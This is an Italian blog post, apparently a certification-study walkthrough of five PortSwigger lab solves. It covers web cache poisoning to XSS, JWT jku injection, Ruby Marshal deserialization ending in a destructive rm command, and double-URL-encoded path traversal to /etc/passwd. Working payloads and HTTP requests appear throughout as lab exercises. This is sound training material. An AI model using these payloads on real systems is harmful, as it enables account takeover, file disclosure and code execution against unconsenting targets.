---
layout: post
title: "Lasciar guidare lo strumento: seconda sessione a freddo sul Mystery Lab vero"
date: 2026-11-30
categories: [web-security, walkthrough]
tags: [portswigger, bscp, mystery-lab, burp-suite, web-cache-poisoning, xss, jwt, insecure-deserialization, path-traversal, identification]
excerpt: "Seconda sessione sul Mystery Lab vero di PortSwigger, obiettivo nascosto. Li ho risolti tutti e cinque in fretta, e quasi è questa la parte scomoda: lo Scanner di Burp ne ha nominati quattro, e due li avevo già incontrati in post precedenti e riconosciuti a colpo d'occhio. La sessione ha smesso di misurare 'capire lo stage' e ha iniziato a misurare qualcosa di più silenzioso: confermare la variante e costruire la chain una volta che il tool ti ha dato l'etichetta."
lang: it
page_id: the-scanner-named-it
permalink: /posts/the-scanner-named-it/
---

Cinque lab, tutti risolti, nessuno oltre il quarto d'ora circa. Lo Scanner ne ha nominati quattro su cinque di netto, e due li ho riconosciuti da un singolo header e un singolo magic byte prima ancora che Burp finisse — perché li avevo incontrati in post precedenti e la libreria di pattern inizia finalmente a rendere. [La volta scorsa]({% post_url 2026-11-29-prima-sessione-mystery-lab-vera %}) la parte difficile era nominare lo *stage* senza che nessuno me lo dicesse; persi due minuti su un login che mentiva su quale stage fossi perfino. Stavolta lo stage si è nominato quasi da solo, ed è esattamente il lavoro delle ripetizioni. Quindi la domanda che questa sessione ha davvero affilato non è "so risolverli" — tre mesi di pratica hanno già risposto — è dove viva il vantaggio vero una volta che il tool ti passa la categoria gratis. In breve: non nell'etichetta che lo Scanner stampa, ma nella variante sotto di essa e nella chain che costruisci da lì. È il layer su cui ha girato tutta questa sessione.

Il setup è lo stesso della [prima sessione a freddo]({% post_url 2026-11-29-prima-sessione-mystery-lab-vera %}): il Mystery Lab vero di PortSwigger, nessun filtro sullo step, nessun indizio sul topic, obiettivo nascosto al caricamento, casuale su tutti gli stage. Cinque roll. L'unica cosa che ho cambiato è che ho smesso di essere timido con lo Scanner — dove l'altra volta lasciavo che un tool identificasse due lab su cinque e lo segnalavo come una confessione, stavolta ho puntato Burp sulle cose presto e spesso, e il dato interessante è *dove ha funzionato, dove mi ha portato solo a metà strada, e l'unico punto in cui mi ha fatto tutto il lab da solo.*

## Scoreboard

| # | Lab | Stage | Interattivo? | Nominato da | La lettura a freddo |
|---|---|---|---|---|---|
| 1 | Web cache poisoning via `X-Forwarded-Host` → XSS | 1 | Sì | Scanner (scan intero su `GET /`) | Login respinto → ipotesi Stage 1; stavolta *era* Stage 1 |
| 2 | JWT `jku` header injection | 2 | No | Scan mirato sul token (Certain) | Credenziali valide → JWT in sessione → già visto |
| 3 | Ruby deserialization (chain documentata) | 3 | No | Scanner ("Serialized object") | `BAh` nel cookie = Ruby Marshal, nominato prima di decodificare il resto |
| 4 | Path traversal, superfluous URL-decode | 3 | No | Scanner — *e il suo payload l'ha risolto* | L'unico lab che il tool ha fatto da capo a fondo |
| 5 | Web cache poisoning via `utm_content` unkeyed → XSS | 1 | Sì | Scanner (XSS + cache poisoning) | Due finding; la skill era vedere che erano una chain sola |

Tre dei cinque erano abbastanza nuovi da farci un pensiero. Due — il `jku` e la chain Ruby — li avevo già scritti prima, e questo post non li rispiega da zero; sarebbe disonesto rispetto a come la sessione è andata davvero, cioè *riconoscimento, non ragionamento*. Linko i walkthrough completi e spendo le parole su cosa è stato diverso la seconda volta.

## La sessione

### Roll 1 — Il login che stavolta diceva la verità (web cache poisoning → XSS)

`wiener:peter` respinto, e con lui le alternative ovvie. La sessione scorsa quel segnale esatto era una trappola — un login rifiutato che non c'entrava niente col bug tre stage più in basso. Quindi mi sono preparato allo stesso depistaggio. Ma avevo anche interiorizzato la correzione di quel post: *un login è un candidato per lo Stage 1, non una prova — conferma lo stage con un test economico prima di impegnarti.* Il test economico qui era solo uno Scan attivo intero su `GET /` — non un crawl, una richiesta sola, tutti i suoi insertion point in un colpo. È tornato con due finding impilati sulla home:

> **Web cache poisoning** · **External service interaction (HTTP)** — entrambi su `GET /`, via `X-Forwarded-Host`.

Il server prendeva `X-Forwarded-Host` e ci costruiva lo `src` di uno script importato, senza nessuna validazione:

```http
GET / HTTP/2
Host: TARGET.web-security-academy.net
X-Forwarded-Host: exploit-ID.exploit-server.net
```

```html
<script type="text/javascript"
  src="//exploit-ID.exploit-server.net/resources/js/tracking.js"></script>
```

Due fatti fanno questo lab, e vivono su due layer diversi che falliscono in modo indipendente. **Layer HTTP:** l'host di uno script importato è sotto controllo dell'attaccante, quindi se ospito un `/resources/js/tracking.js` sull'exploit server, viene eseguito nell'origin del target. Da solo è una self-XSS — starei attaccando il mio stesso browser. **Layer cache:** `X-Forwarded-Host` è *unkeyed* — non fa parte della cache key, quindi la risposta avvelenata finisce in cache e viene servita a *chiunque* chieda `GET /`. È la cache che trasforma la self-XSS in una XSS consegnata. È il pattern da nominare ad alta voce, perché è tutto il punto del web cache poisoning all'esame: **non è quasi mai un bug in sé — è un meccanismo di consegna per una XSS che la vittima altrimenti non triggererebbe mai.**

L'exploit server ospita il payload, e il `Content-Type` non è opzionale:

```
File:  /resources/js/tracking.js
Head:  Content-Type: application/javascript; charset=utf-8
Body:  alert(document.cookie)
```

Servi quel body come qualsiasi cosa diversa da un MIME type da script e il `<script src>` lo scarica e si rifiuta silenziosamente di eseguirlo — il tipo di fallimento in cui l'exploit è perfetto e la pagina non fa niente. La cache l'ho confermata nel modo onesto: mando la richiesta con l'header malevolo, guardo `X-Cache: miss` diventare `X-Cache: hit` alla ripetizione, e so che il prossimo visitatore riceve la copia in cache. **Stage 1, interattivo** — la vittima simulata carica la home e lo script in cache parte. Stavolta il login non mentiva: i lab di foothold di solito *non* ti danno le credenziali, quindi un `wiener:peter` respinto era coerente con lo Stage 1 fin dall'inizio. Stesso segnale della sessione scorsa, conclusione opposta — e la differenza è stata un test economico, non un intuito.

### Roll 2 — Già visto (JWT `jku` header injection)

Le credenziali funzionavano. Loggato dritto dentro, il che significa che il login è solo la porta e il bug è dietro — Stage 2 o 3. Il cookie di sessione era un JWT, e l'header portava un `kid`, che è già un tell: `kid` significa che il server sceglie la chiave di verifica da un valore che *io* controllo. La mossa botesjuan: uno Scan mirato sul singolo insertion point del cookie — non un crawl — ed è tornato quasi subito.

> **JWT arbitrary `jku` header supported** — Severity High, Confidence **Certain**.

È il lab esatto che ho spiegato nella [prima sessione a freddo]({% post_url 2026-11-29-prima-sessione-mystery-lab-vera %}), fino al livello di Confidence. Il server si fida dell'header `jku` del token, recupera una chiave pubblica da qualunque URL quell'header nomina, e verifica contro *quella* chiave — quindi una chiave che ospito io è una chiave con cui firmo io. La chain in JWT Editor: genero una coppia RSA nuova, esporto la metà pubblica come JWK Set sull'exploit server, punto `jku` lì, tengo il `kid` identico tra token e JWK, imposto `sub` a `administrator`, firmo con la mia privata. `GET /admin` → `200`.

La cosa onesta da mettere a verbale non è la chain — è il *cronometro*. La prima volta l'ho ragionata: perché ospitare la chiave funziona, perché il `kid` deve combaciare, perché `jku` punta all'exploit server e non a Collaborator. Stavolta niente di tutto questo. Ho visto "jku" nell'advisory e avevo già le mani in JWT Editor. Non è un me più intelligente; è un *secondo* me, e l'esame premia il secondo. **Stage 2, non interattivo.** Lo Scanner ha anche segnalato "Email addresses disclosed" nello stesso passaggio — l'ho ignorato, correttamente, come rumore. Sapere quali finding buttare via è parte dell'identificare in fretta.

### Roll 3 — Il formato è lungo due byte (Ruby deserialization)

Lo Scanner ha segnalato **"Serialized object in HTTP message"** sul cookie `session`, e il cookie iniziava per `BAh`. Quel prefisso è tutta la diagnosi: `BAh` è il base64 di `\x04\x08`, l'header magico del **Ruby Marshal**. Non mi serviva decodificare il resto per sapere il lab — i primi tre caratteri nominano il formato come `jku` ha nominato il Roll 2. Vale la pena tenerlo come riflesso, perché i blob serializzati si annunciano nei primi byte:

| Prefisso base64 | Formato | Byte reali |
|---|---|---|
| `rO0` | Java | `AC ED` |
| `BAh` | Ruby Marshal | `04 08` |
| `Tzo` / `Tz` | PHP (`O:`) | `O:` |
| `eyJ` | JSON / JWT | `{"` |

Questo lab esatto l'avevo risolto nella [sessione dello step tre]({% post_url 2026-11-27-dieci-roll-nel-terzo-step %}), e l'insight di fondo regge: il premio non è nei *dati* dell'oggetto — cambiare `username` non fa nulla — è nella **catena di classi** che fai istanziare al server, scalando i gadget della stdlib finché uno raggiunge `Kernel#system`. È il lab Ruby documentato, quindi la chain la prendi pubblicata invece di inventarla. Ho preso lo script della universal gadget chain di vakzz (quello che PortSwigger linka nella soluzione) e l'ho eseguito dentro un container con la versione pinnata, perché l'unico vero rabbit hole qui è il runtime — la chain è costruita per Ruby 2.x e generarla sotto un Ruby 3.x di sistema rischia classi disallineate che muoiono a `Marshal.load`:

```bash
podman run --rm -v "$PWD":/app:Z -w /app ruby:2.7 ruby ruby_payload.rb
```

Il base64 che ne è uscito decodifica nel grafo delle classi, che finisce dove finisce sempre:

```
Gem::SpecFetcher → Gem::Installer → Gem::Requirement → Gem::Package::TarReader
→ Net::BufferedIO → Net::WriteAdapter → Gem::RequestSet
→ Kernel#system("rm /home/carlos/morale.txt") → resolve
```

Lo infili nel cookie `session`, una richiesta triggera `Marshal.load`, la chain si srotola in una shell. **Stage 3, non interattivo.** Nessun pensiero nuovo — ho riconosciuto il formato, preso la chain, pinnato il runtime, come prima. La frase da esame è invariata: *il payload è il grafo delle classi, non i dati.*

### Roll 4 — Quello che il tool ha risolto da solo (path traversal, superfluous URL-decode)

È il roll che ha spinto il tema della sessione oltre il "lascia che il tool identifichi". Uno Scan mirato sull'endpoint `image` è tornato con:

> **File path traversal** — Severity High, Confidence Firm, sul parametro `filename`.

Ed ecco la parte che continuo a rigirarmi: il proof-of-concept dello Scanner *era la soluzione*. Non ho dovuto aggiustare niente. La richiesta che ha risolto il lab è quella che mi ha passato Burp:

```http
GET /image?filename=%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd HTTP/2
```

Guarda il `%25`. È **doppia URL-encode**: `%252e` decodifica una volta in `%2e`, poi di nuovo in `.`; `%252f` → `%2f` → `/`. Il payload è `../` avvolto due volte, e quel dettaglio nomina la variante esatta del lab — **sequenze di traversal strippate con un superfluous URL-decode applicato.** Il server decodifica *due volte*: al primo passaggio un filtro cerca `../` e lo strippa, ma vede solo `%2e%2e%2f` — ancora encodato una volta, non ancora riconoscibile come traversal — quindi passa il filtro intatto, e un secondo decode lo trasforma in `../` vero quando il controllo è già alle spalle. Il tell per l'esame è secco: **se `../` nudo e `%2e%2e%2f` singolo sono entrambi bloccati ma `%252e...` passa, il server sta decodificando più di una volta**, e il prefisso `%25` è la firma di quel doppio decode.

Vale la pena essere precisi su cosa è successo qui: lo Scanner ha fatto l'identificazione *e* prodotto l'exploit funzionante, e io ho letto il meccanismo a ritroso dal payload dopo. È l'estremo di "lascia guidare il tool" — identificazione e sfruttamento collassati in un unico scan — e sotto pressione d'esame è esattamente quello che vuoi. L'abitudine che lo tiene affilato invece che passivo è economica: ricostruisci il payload a mano una volta che l'hai capito, così `%252e` che batte un filtro a doppio decode è qualcosa a cui sapresti arrivare a freddo, non solo qualcosa che sai rileggere. È la differenza tra chi per caso lancia uno scanner e chi saprebbe finire il lavoro anche senza. **Stage 3, non interattivo.**

### Roll 5 — Due finding, una chain (web cache poisoning via `utm_content` unkeyed)

L'ultimo roll mi ha messo davanti *due* vulnerabilità sul pannello dello Scanner, e tutta la sfida era vedere che erano una:

> **Cross-site scripting (reflected)** · **Web cache poisoning [2]**

La reflected XSS stava in un parametro tipo `postId`, rimbalzata dritta nella pagina di conferma senza escaping:

```http
GET /post/comment/confirmation?postId=8gds7l'%3e%3cscript%3ealert(1)%3c%2fscript%3er417m HTTP/2
```

Da sola, una reflected XSS in un parametro di query vale poco — colpisce solo chi clicca il tuo link costruito. È il secondo finding a renderla un lab. Burp ha segnalato **web cache poisoning**, e l'input su cui si è agganciato era `utm_content` — un parametro di tracking che la cache, per convenzione, **esclude dalla cache key** (così i link di marketing non frammentano la cache) ma che l'applicazione comunque **riflette nella risposta**. Quella combinazione è tutto il bug: avveleni una volta, e la pagina in cache porta lo script a chiunque carichi l'URL semplice senza il parametro.

```http
GET /?utm_content='/><script>alert(1)</script> HTTP/2
```

`miss` alla prima richiesta, `hit` alla ripetizione, e da lì in poi la home serve il mio `<script>` a ogni visitatore — stavolta nessun exploit server, perché il payload viaggia inline nel parametro riflesso invece che in un file esterno. **Stage 1, interattivo** — alla vittima basta visitare la home.

Ed ecco perché questo roll è la chiusura che la sessione meritava: **è il Roll 1 vestito diverso.** Entrambi sono web cache poisoning come meccanismo di consegna per una XSS. L'input unkeyed del Roll 1 era un *header* (`X-Forwarded-Host`) puntato su uno script ospitato; quello del Roll 5 era un *parametro di query* (`utm_content`) che portava uno script inline. Stessa tecnica, stesso stage, stessa interattività — due input unkeyed diversi. La sessione ha aperto e chiuso sulla stessa idea, e l'unica cosa cambiata è quale parte della richiesta la cache si è dimenticata di keyare.

## Il pattern

La lezione della sessione scorsa era che il primo errore di solito è lo *stage*, non l'exploit. Questa sessione lo stage si è nominato quasi da solo — lo Scanner mi ha passato quattro etichette su cinque, e due di quelle le avrei nominate da un singolo prefisso comunque. Quindi il pattern emerso è diverso: **quando il tool nomina lo stage in modo affidabile, la skill scende di un layer — a confermare la variante e costruire la chain.** È lì che tutti e cinque questi lab vivevano davvero. Burp ha detto "path traversal", ma *superfluous URL-decode* vs *null byte* vs *validazione sull'inizio del path* è un payload diverso ciascuno, ed è il `%252e` ad avermi detto quale. Burp ha detto "web cache poisoning", ma se l'input unkeyed è un header o un parametro `utm_` cambia tutto l'exploit. Burp ha detto "serialized object", ma Java, Ruby e PHP sono tre cacce al gadget diverse. L'identificazione che il tool ti dà è una *categoria*; il lab è la *variante dentro di essa*, e nessuno scanner nomina la variante gratis.

Il secondo filo riguarda di cosa è fatta quella velocità. **Due su cinque erano repliche, riconosciute a vista.** È la [ruota che inizia a ripetersi]({% post_url 2026-11-19-la-ruota-inizia-a-ripetersi %}): il pool è finito, e una libreria di pattern abbastanza profonda da far muovere le mani prima che il cervello debba intervenire è esattamente l'asset che vuoi il giorno dell'esame. La disciplina che tiene onesta una libreria di pattern è accoppiare ogni riconoscimento veloce al meccanismo che gli sta sotto — saper dire *perché* un JWK ospitato sconfigge la firma, non solo *che* lo fa — perché è il muscolo su cui ripieghi il giorno in cui lo Scanner valuta un finding "Tentative" invece di "Certain". Il riconoscimento ti dà la categoria in secondi; capire il meccanismo è ciò che ti fa possedere la variante che il tool non ha nominato. Li voglio entrambi, e si costruiscono in posti diversi: le ripetizioni costruiscono il riconoscimento, e i write-up come questo — dove devo spiegare la chain per renderla leggibile — costruiscono la comprensione.

Il terzo filo è pratico e gioca a mio favore: **lo Scanner si è guadagnato il posto questa sessione, e il Roll 4 è la prova.** Uno scan mirato — un insertion point, mai un crawl — ha nominato quattro lab e, una volta, *era* l'exploit. La disciplina che tiene tutto questo onesto invece che pigro è quella del post scorso: lascia che il tool identifichi, poi leggi il sorgente, conferma la variante, costruisci la chain da solo. Nel Roll 4 ho saltato i passaggi di mezzo perché il tool li ha collassati, e l'ho segnalato per quello che è.

## Esame e campo

**I tell di identificazione, dal più veloce.** Un login che rifiuta le credenziali standard è un *candidato* per un foothold di Stage 1, non una prova — i lab di foothold spesso non ti danno le credenziali, quindi conferma lo stage con un test economico (un singolo scan mirato su `GET /`) prima di impegnarti. Uno script importato il cui host viene da un header di richiesta è web cache poisoning in attesa di accadere — verifica se quell'header è *unkeyed* guardando `X-Cache` passare da `miss` a `hit`. Un JWT in sessione con un header `jku`/`jwk`/`kid` è una chiave che puoi influenzare; uno scan mirato sul cookie di solito nomina quale. Un blob serializzato è un problema di identificazione del formato risolto nei primi tre caratteri base64 — `BAh` Ruby, `rO0` Java, `Tzo` PHP — poi prendi la chain documentata e pinni il runtime che la costruisce. Un parametro tipo `filename` bloccato su `../` nudo ma che passa `%252e` significa che il server decodifica due volte: superfluous URL-decode. E una reflected XSS che Burp segnala *anche* come cacheabile non è mai due bug — è una chain, e l'input unkeyed (spesso un parametro `utm_`) è la consegna.

**Il web cache poisoning è consegna, non destinazione.** Entrambi i roll di chiusura fanno lo stesso punto da esame: il cache poisoning da solo vale quasi nulla — il guadagno è che serve una XSS a una vittima che non cliccherebbe mai il tuo link. Quando trovi un input unkeyed, la domanda non è mai "è questo il bug", è "cosa consegna, e a chi". Inquadralo come il layer di trasporto per un bug client-side e smetterai di trattare l'avvelenamento come il traguardo.

**Interattivo o no.** Tre di questi cinque erano non interattivi — JWT, Ruby deserialization, path traversal — che è il profilo che vuoi sotto il cronometro, perché niente aspetta una vittima simulata. I due roll di web cache poisoning avevano bisogno che la vittima caricasse la home; va bene, ma metti in conto l'attesa e conferma che la cache stia davvero servendo il tuo avvelenamento (`X-Cache: hit`) prima di dare per scontato che la vittima lo riceva.

**La chain è dove vive il lab.** La cosa che direi a me stesso a tre settimane dall'esame: lo Scanner che nomina lo stage è l'*inizio* del cronometro, non la fine. Burp ti dirà "path traversal" e "serialized object" e "web cache poisoning" tutto il giorno; l'esame si vince nel divario tra quell'etichetta e una richiesta funzionante — il `%252e` che rivela il doppio decode, il `Content-Type` che fa eseguire lo script, il `kid` che deve combaciare. Allena il divario, non l'etichetta.

## Cosa viene dopo

La sessione scorsa dissi che il mio punto debole era l'identificazione dello stage senza informazioni, e il piano era più roll a freddo finché nominare lo stage non fosse automatico. Tre settimane di quello hanno funzionato: questa sessione lo stage raramente mi ha bloccato. Quindi la metrica scende di un layer, a dove l'esame si decide davvero. Non è più "quanto ci metto a nominare lo stage"; è **"una volta che lo Scanner mi dà la categoria, quanto pulitamente possiedo la variante e costruisco la chain?"** Lo Scanner resta acceso — è uno strumento d'esame legittimo e usarlo bene è una skill a sé — ma smetto di trattare la sua etichetta come il traguardo. Le prossime sessioni aggiungono due abitudini: dopo ogni solve, ricostruire il meccanismo da zero, così so di averlo capito e non solo cliccato; e cercare di proposito i lab che lo Scanner valuta solo *Tentative*, perché sono quelli che testano se so finire ciò che il tool può solo iniziare. Quando possedere la variante sarà automatico come lo è diventato nominare lo stage, prenoto l'esame.

## Takeaway

- Quando lo Scanner nomina in modo affidabile lo *stage*, la skill scende di un layer alla *variante*: "path traversal" è una categoria, ma `%252e` che batte un filtro che blocca `%2e%2e%2f` nomina il lab esatto (superfluous URL-decode) e il payload esatto.
- I blob serializzati annunciano il formato nei primi tre caratteri base64 — `BAh` Ruby Marshal, `rO0` Java, `Tzo` PHP — quindi l'identificazione è istantanea; il lavoro è prendere la gadget chain documentata e pinnare il runtime che la costruisce.
- Il web cache poisoning è un meccanismo di consegna, non una destinazione: un header unkeyed (`X-Forwarded-Host`) e un parametro di query unkeyed (`utm_content`) sono la stessa tecnica che consegna la stessa XSS — confermalo con `X-Cache: miss`→`hit`.
- Riconoscere un lab a vista (`jku`, la chain Ruby) è un asset costruito, non una scorciatoia — le ripetizioni ti rendono veloce all'esame, e quella velocità la tieni onesta accoppiando ogni riconoscimento veloce al meccanismo che gli sta sotto, così sei pronto il giorno in cui il tool valuta un finding solo "Tentative".
- Lascia che il tool identifichi, poi conferma la variante e costruisci la chain da solo — e quando uno scan ti passa l'exploit funzionante bello e pronto (Roll 4), ricostruisci comunque il payload a mano, così la comprensione tiene il passo della velocità.

## Riferimenti utili

- [PortSwigger Web Security Academy: Web cache poisoning](https://portswigger.net/web-security/web-cache-poisoning) · [JWT attacks](https://portswigger.net/web-security/jwt) · [Insecure deserialization](https://portswigger.net/web-security/deserialization) · [Path traversal](https://portswigger.net/web-security/file-path-traversal) · [Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/reflected)
- [PortSwigger: Web cache poisoning via an unkeyed header](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws) · [via an unkeyed query parameter](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws#web-cache-poisoning-via-an-unkeyed-query-string) · [File path traversal with superfluous URL-decode](https://portswigger.net/web-security/file-path-traversal/lab-superfluous-url-decode) · [JWT bypass via jku header injection](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-jku-header-injection)
- [La prima sessione vera sul Mystery Lab — nominare lo stage a freddo]({% post_url 2026-11-29-prima-sessione-mystery-lab-vera %}) · [La ruota inizia a ripetersi]({% post_url 2026-11-19-la-ruota-inizia-a-ripetersi %}) · [Dieci roll nel terzo step]({% post_url 2026-11-27-dieci-roll-nel-terzo-step %}) · [Mystery Pool — lo strumento filtrato su cui mi sono allenato prima]({% post_url 2026-10-04-mystery-pool-strumento %})
- [vakzz — universal Ruby deserialization gadget chain](https://devcraft.io/2021/01/07/universal-deserialisation-gadget-for-ruby-2-x-3-x.html) · [botesjuan — Burp Suite Certified Practitioner Exam Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study) · [I miei appunti d'esame BSCP](https://github.com/matteo-brandolino/bscp-exam-notes)

*Tutte le tecniche mostrate sono state eseguite in un ambiente di laboratorio isolato (la Web Security Academy di PortSwigger). Attaccare sistemi che non possiedi o per cui non hai un'autorizzazione scritta è illegale nella maggior parte delle giurisdizioni.*
